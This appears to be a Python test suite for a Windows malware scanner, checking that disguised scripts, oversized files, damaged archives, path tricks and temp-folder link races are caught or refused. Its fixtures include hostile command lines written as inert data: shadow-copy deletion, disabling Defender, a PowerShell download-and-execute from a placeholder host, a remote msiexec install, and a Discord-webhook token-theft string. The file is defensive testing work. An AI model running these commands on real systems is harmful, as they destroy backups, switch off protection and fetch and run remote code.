# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""A file Ellis scans must not be able to hide behind its first bytes or a read limit, or stall the scanner; the page
bridge, the system check, the temporary-file clean-up and the administrator scripts check what they are given.
Every fixture is harmless text or bytes written by the test; nothing here is run."""
import base64
import io
import json
import os
import subprocess
import sys
import tarfile
import threading
import time
import unittest
import zipfile
from unittest import mock

from tests import _env
import engine as E
import protect as P
import syscheck as S
import tools as T
import elevate as V
import app as A

MB = 1024 * 1024
# two lines that the script check rates High on their own; as text in a fixture they do nothing
BAD = 'vssadmin delete shadows /all /quiet\r\nSet-MpPreference -DisableRealtimeMonitoring $true\r\n'


def scan(path):
    return list(E.scan_files([path], {'defender': False, 'online': False}))[0]


def read(*parts, mode='r'):
    with open(os.path.join(*parts), mode, encoding=None if 'b' in mode else 'utf-8') as f:
        return f.read()


def write(path, data):
    with open(path, 'wb') as f:
        f.write(data if isinstance(data, bytes) else data.encode())
    return path


class Parsers(unittest.TestCase):
    def setUp(self):
        self.d = _env.work_dir('review')

    def test_script_that_starts_like_a_pdf_is_still_read_as_a_script(self):
        plain = scan(write(os.path.join(self.d, 'plain.ps1'), BAD))
        self.assertGreaterEqual(plain['score'], 45)
        for name, head in (('pdf.ps1', b'# %PDF-1.7\r\n'), ('pdf.bat', b'rem %PDF-1.7\r\n'), ('zip.bat', b'PK\x03\x04\r\n')):
            r = scan(write(os.path.join(self.d, name), head + BAD.encode()))
            self.assertGreaterEqual(r['score'], plain['score'], name)
            self.assertTrue(any('dressed up' in t for _, t, _ in r['reasons']), name)

    def test_real_pdf_is_not_called_a_dressed_up_script(self):
        r = scan(write(os.path.join(self.d, 'paper.pdf'), b'%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF\n'))
        self.assertFalse(any('dressed up' in t for _, t, _ in r['reasons']))

    def test_unclosed_refresh_tags_do_not_stall_the_scan(self):
        p = write(os.path.join(self.d, 'page.html'), '<html>' + '<meta http-equiv="refresh" ' * 16000)
        t = time.time()
        scan(p)
        self.assertLess(time.time() - t, 5)

    def test_refresh_redirect_is_still_found(self):
        r = E.new_result('x')
        with mock.patch.object(E, 'judge_url') as j:
            E.analyze_web(r, b'<meta http-equiv="refresh" content="0; url=http://example.invalid/a">', 'a.html')
        self.assertEqual(j.call_args[0][1], 'http://example.invalid/a')

    def test_archive_entry_named_with_thousands_of_spaces_does_not_stall(self):
        p = os.path.join(self.d, 'spaces.zip')
        with zipfile.ZipFile(p, 'w') as z:
            z.writestr(' ' * 60000, b'x')
        t = time.time()
        scan(p)
        self.assertLess(time.time() - t, 5)
        r = E.new_result('x')
        E.name_checks(r, 'invoice.pdf' + ' ' * 40 + '.exe')
        self.assertTrue(any('long run of spaces' in t for _, t, _ in r['reasons']))

    def test_script_longer_than_the_read_limit_is_not_reported_clean(self):
        # scripts are read in windows up to 32 MB; past that the result says it is partly checked
        r = scan(write(os.path.join(self.d, 'padded.ps1'), b'#' + b'A' * (33 * MB) + b'\r\n' + BAD.encode()))
        self.assertTrue(r.get('incomplete'))
        self.assertTrue(any('only the first' in t for _, t, _ in r['reasons']))

    def test_class_hidden_behind_thousands_of_others_is_still_read(self):
        p = os.path.join(self.d, 'mod.jar')
        with zipfile.ZipFile(p, 'w') as z:
            for i in range(3001):
                z.writestr(f'a/C{i}.class', b'x')
            z.writestr('a/Last.class', b'\xca\xfe\xba\xbe https://discord.com/api/webhooks/1/x accessToken getSession')
        alone = os.path.join(self.d, 'alone.jar')
        with zipfile.ZipFile(alone, 'w') as z:
            z.writestr('a/Last.class', b'\xca\xfe\xba\xbe https://discord.com/api/webhooks/1/x accessToken getSession')
        self.assertGreaterEqual(scan(alone)['score'], 20)
        self.assertGreaterEqual(scan(p)['score'], scan(alone)['score'])

    def test_tar_with_entries_after_a_damaged_block_is_incomplete(self):
        def entry(name, data):
            b = io.BytesIO()
            with tarfile.open(fileobj=b, mode='w', format=tarfile.USTAR_FORMAT) as t:
                ti = tarfile.TarInfo(name)
                ti.size = len(data)
                t.addfile(ti, io.BytesIO(data))
            raw = b.getvalue()
            return raw[:512 + (len(data) + 511) // 512 * 512]
        good = entry('readme.txt', b'hello') + entry('notes.txt', b'more') + b'\0' * 1024
        bad = entry('readme.txt', b'hello') + b'\xff' * 512 + entry('run.bat', BAD.encode()) + b'\0' * 1024
        self.assertFalse(scan(write(os.path.join(self.d, 'good.tar'), good)).get('incomplete'))
        self.assertTrue(scan(write(os.path.join(self.d, 'bad.tar'), bad)).get('incomplete'))

    def test_zip_that_cannot_be_opened_is_incomplete(self):
        b = io.BytesIO()
        with zipfile.ZipFile(b, 'w') as z:
            z.writestr('a.txt', b'hello')
        raw = b.getvalue().replace(b'PK\x01\x02', b'PK\x09\x09')
        self.assertTrue(scan(write(os.path.join(self.d, 'broken.zip'), raw)).get('incomplete'))


class Bridge(unittest.TestCase):
    def test_show_in_folder_never_touches_a_network_path(self):
        with mock.patch.object(A.os.path, 'exists', return_value=True) as ex, mock.patch.object(A.subprocess, 'Popen') as po:
            for bad in (r'\\198.51.100.7\share\a.txt', r'\\?\UNC\host\share\a', '//host/share/a', r'\\.\pipe\x', 'a.txt',
                        r'C:\a.txt:stream', '', None, 5):
                self.assertFalse(A.Core.show_in_folder(bad)['ok'], bad)
            ex.assert_not_called()
            po.assert_not_called()
            self.assertTrue(A.Core.show_in_folder(r'C:\Users\Public\a.txt')['ok'])
            po.assert_called_once()

    def test_stop_only_ends_the_program_it_was_asked_about(self):
        child = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)'])
        try:
            real = S.list_processes(want_cmd=False)[child.pid]['path']
            P.stop_pids([child.pid], os.path.join(os.path.dirname(real), 'something-else.exe'))
            time.sleep(0.3)
            self.assertIsNone(child.poll(), 'a process running a different program was ended')
            self.assertEqual(P.stop_pids([child.pid], real), [child.pid])
        finally:
            child.kill()
            child.wait()

    def test_allow_without_a_scan_result_still_ties_the_entry_to_the_content(self):
        p = write(os.path.join(_env.work_dir('allow'), 'tool.exe'), b'harmless fixture')
        c = object.__new__(A.Core)
        c.lock = threading.RLock()
        c.items = {'e1': {'kind': 'event', 'data': {'path': p}}}
        with mock.patch.object(P, 'log_event'), mock.patch.object(A.Core, 'confirm', return_value=True) as asked:
            out = c.allow_item('e1')
        self.assertTrue(out['ok'])
        asked.assert_called_once()                              # nothing is known about the file, so Windows asks first
        import hashlib
        self.assertEqual(out['entry'].get('sha256'), hashlib.sha256(b'harmless fixture').hexdigest())

    def test_window_only_accepts_its_own_address(self):
        pre = 'http://127.0.0.1:42001/'
        self.assertTrue(A.same_origin('http://127.0.0.1:42001/index.html?x=1#y', pre))
        for bad in ('http://127.0.0.1:42001@example.invalid/', 'http://127.0.0.1:420011/', 'https://127.0.0.1:42001/',
                    'http://127.0.0.1.example.invalid:42001/', 'http://user@127.0.0.1:42001/', 'file:///C:/a.html',
                    'http://[::1', ''):
            self.assertFalse(A.same_origin(bad, pre), bad)
        self.assertFalse(A.same_origin(pre, ''))

    def test_demo_switch_is_ignored_inside_the_real_window(self):
        js = read(_env.ROOT, 'ui', 'app.js')
        self.assertIn("params.has('demo') && !(window.chrome && window.chrome.webview)", js)
        self.assertEqual(js.count("params.has('demo')"), 1)

    def test_deeply_nested_json_is_skipped_not_fatal(self):
        deep = '[' * 100000 + ']' * 100000
        try:
            json.loads(deep)
            self.skipTest('this Python parses it without a RecursionError')
        except RecursionError:
            pass
        d = os.path.join(_env.work_dir('req'), 'requests')
        os.makedirs(d)
        write(os.path.join(d, 'a.json'), deep)
        with mock.patch.object(A, 'REQ_DIR', d):
            self.assertEqual(A.take_scan_requests(), [])
        self.assertEqual(os.listdir(d), [])
        with mock.patch.object(P, 'HISTORY_FILE', write(os.path.join(d, 'h.jsonl'), deep + chr(10))):
            self.assertEqual(P.history_read(), [])


class SystemCheck(unittest.TestCase):
    def test_ipv4_inside_ipv6_is_judged_as_ipv4(self):
        for ip in ('::ffff:8.8.8.8', '8.8.8.8', '2606:4700::1111', '100.128.0.1', '172.32.0.1'):
            self.assertFalse(S.is_private(ip), ip)
        for ip in ('::ffff:192.168.1.5', '10.1.2.3', '127.0.0.1', '::1', 'fe80::1%12', '169.254.3.4', '0.0.0.0', '::',
                   '100.64.0.1', '172.16.5.5', '192.168.0.1'):
            self.assertTrue(S.is_private(ip), ip)

    def test_long_start_up_command_does_not_stall(self):
        t = time.time()
        S.lolbin_cmd('msiexec ' * 60000)
        self.assertLess(time.time() - t, 3)
        self.assertTrue(S.lolbin_cmd('msiexec /i https://example.invalid/a.msi /qn'))
        self.assertFalse(S.lolbin_cmd(r'"C:\Program Files\App\app.exe" --minimized'))

    def test_own_helper_is_known_by_pid_not_by_parent(self):
        src = read(_env.ROOT, 'syscheck.py')
        self.assertNotIn("who['is_self']", src)
        child = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)'])
        try:
            self.assertFalse(V.own_child(child.pid))
            V.OWN_CHILDREN.add(child)
            self.assertTrue(V.own_child(child.pid))
        finally:
            child.kill()
            child.wait()
        self.assertFalse(V.own_child(child.pid))

    def test_one_malformed_browser_file_does_not_end_the_extension_check(self):
        d = _env.work_dir('ext')
        local, roaming = os.path.join(d, 'Local'), os.path.join(d, 'Roaming')
        root = os.path.join(local, 'Google', 'Chrome', 'User Data')
        write(os.makedirs(os.path.join(root, 'Broken'), exist_ok=True) or os.path.join(root, 'Broken', 'Preferences'), '[]')
        write(os.makedirs(os.path.join(root, 'Odd'), exist_ok=True) or os.path.join(root, 'Odd', 'Preferences'),
              json.dumps({'extensions': {'settings': {'a' * 32: 'not a dict', 'b' * 32: {'location': 1, 'manifest': 7}}}}))
        prof = os.path.join(roaming, 'Mozilla', 'Firefox', 'Profiles', 'x.default')
        os.makedirs(prof)
        write(os.path.join(prof, 'extensions.json'), json.dumps({'addons': [
            'junk', {'type': 'extension', 'id': 'one@example.invalid', 'location': 'app-profile', 'signedState': None,
                     'defaultLocale': {'name': 'Unsigned One'}}]}))
        with mock.patch.object(S, 'LOCAL', local), mock.patch.object(S, 'APPDATA', roaming):
            out = S.audit_extensions()
        self.assertTrue(any('Unsigned One' in str(f) for f in out), out)


class TempCleanUp(unittest.TestCase):
    def test_folder_that_is_never_a_temporary_folder_is_refused(self):
        home = _env.work_dir('home')
        local = os.path.join(home, 'AppData', 'Local')
        docs, tmp = os.path.join(home, 'Documents', 'x'), os.path.join(local, 'Temp')
        os.makedirs(docs)
        os.makedirs(tmp)
        env = dict(os.environ, USERPROFILE=home, HOMEDRIVE='', HOMEPATH='', LOCALAPPDATA=local,
                   APPDATA=os.path.join(home, 'AppData', 'Roaming'))
        with mock.patch.dict(os.environ, env, clear=True), mock.patch.object(T, '_shell_local_appdata', return_value=local):
            self.assertEqual(os.path.normcase(T.temp_root(tmp)), os.path.normcase(os.path.realpath(tmp)))
            with self.assertRaises(ValueError):
                T.temp_root(docs)
            # as administrator, %TEMP% itself must be the standard folder
            other = os.path.join(local, 'Other')
            os.makedirs(other)
            os.environ['TEMP'] = other
            with mock.patch.object(T, '_is_elevated', return_value=True):
                with self.assertRaises(ValueError):
                    T.temp_root()
                os.environ['TEMP'] = tmp
                self.assertTrue(T.temp_root())

    def test_folder_swapped_for_a_link_during_the_clean_up_loses_nothing_outside(self):
        import _winapi
        d = _env.work_dir('race')
        root, victim = os.path.join(d, 'temp'), os.path.join(d, 'victim')
        sub = os.path.join(root, 'sub')
        os.makedirs(sub)
        os.makedirs(victim)
        old = time.time() - 40 * 86400
        for p in (write(os.path.join(sub, 'keep.txt'), b'temp copy'), write(os.path.join(victim, 'keep.txt'), b'precious'),
                  write(os.path.join(root, 'old.tmp'), b'x'), sub):
            os.utime(p, (old, old))
        real, state = T._delete_checked, {'done': False}

        def swap_then_delete(path, rootn, is_dir=False):
            if not state['done'] and os.path.basename(path) == 'keep.txt':
                state['done'] = True
                os.rename(sub, os.path.join(d, 'moved-away'))
                _winapi.CreateJunction(victim, sub)
            return real(path, rootn, is_dir)

        def swap_then_remove(path, *a, **k):          # the same swap for the code before the fix, which removed by path
            if not state['done'] and os.path.basename(path) == 'keep.txt':
                state['done'] = True
                os.rename(sub, os.path.join(d, 'moved-away'))
                _winapi.CreateJunction(victim, sub)
            return os_remove(path, *a, **k)
        os_remove = os.remove
        with mock.patch.object(T, '_delete_checked', swap_then_delete, create=True), \
                mock.patch.object(T.os, 'remove', swap_then_remove),                 mock.patch.object(T, '_recent', lambda st, cutoff: st.st_mtime > cutoff):
            res = T.temp_delete(root, min_age=600)
        self.assertTrue(state['done'])
        self.assertEqual(read(victim, 'keep.txt', mode='rb'), b'precious')
        self.assertFalse(os.path.exists(os.path.join(root, 'old.tmp')))
        self.assertGreaterEqual(res['deleted'], 1)

    def test_plain_clean_up_still_deletes_old_files_and_empty_folders(self):
        root = os.path.join(_env.work_dir('clean'), 'temp')
        os.makedirs(os.path.join(root, 'a', 'b'))
        old = time.time() - 86400
        ro = write(os.path.join(root, 'a', 'b', 'readonly.tmp'), b'x')
        os.chmod(ro, 0o444)
        for p in (ro, write(os.path.join(root, 'a', 'one.tmp'), b'12345'), os.path.join(root, 'a', 'b'), os.path.join(root, 'a')):
            os.utime(p, (old, old))
        with mock.patch.object(T, '_recent', lambda st, cutoff: st.st_mtime > cutoff):   # creation time cannot be set back
            new = write(os.path.join(root, 'new.tmp'), b'fresh')
            res = T.temp_delete(root, min_age=600)
        self.assertEqual((res['deleted'], res['folders']), (2, 2))
        self.assertEqual(os.listdir(root), ['new.tmp'])
        self.assertTrue(os.path.exists(new))


class AdminScripts(unittest.TestCase):
    def test_scripts_do_not_load_modules_from_a_folder_any_program_can_write(self):
        d = _env.work_dir('mods')
        os.makedirs(os.path.join(d, 'Hij'))
        write(os.path.join(d, 'Hij', 'Hij.psm1'), "function Get-Date { 'REPLACED' }\nExport-ModuleMember -Function Get-Date\n")
        stub = base64.b64decode(V.encoded_command("'x'")).decode('utf-16-le')
        self.assertTrue(stub.startswith('$env:PSModulePath='), stub[:80])
        rc, out, err = V.run_ps_hidden("Write-Output ('year ' + (Get-Date -Format yyyy))", timeout=120,
                                       env=dict(os.environ, PSModulePath=d + ';' + os.environ.get('PSModulePath', '')))
        self.assertEqual(rc, 0, err)
        self.assertNotIn(b'REPLACED', out)
        self.assertRegex(out.decode('utf-8', 'replace'), r'year \d{4}')


class Yara(unittest.TestCase):
    def test_text_rules_also_read_utf16_scripts(self):
        import yararules
        text = 'IEX (New-Object Net.WebClient).DownloadString("http://example.invalid/a.ps1")\r\n'
        if not yararules.scan(text.encode(), 'a.ps1'):
            self.skipTest('YARA is not installed')
        got = yararules.scan(b'\xff\xfe' + text.encode('utf-16-le'), 'a.ps1')
        self.assertIn('PowerShell_Download_And_Execute', [m['rule'] for m in got])
        # a program is still never treated as text
        self.assertEqual(yararules.scan(b'MZ' + b'\0' * 100 + text.encode(), 'a.exe'), [])


if __name__ == '__main__':
    unittest.main()
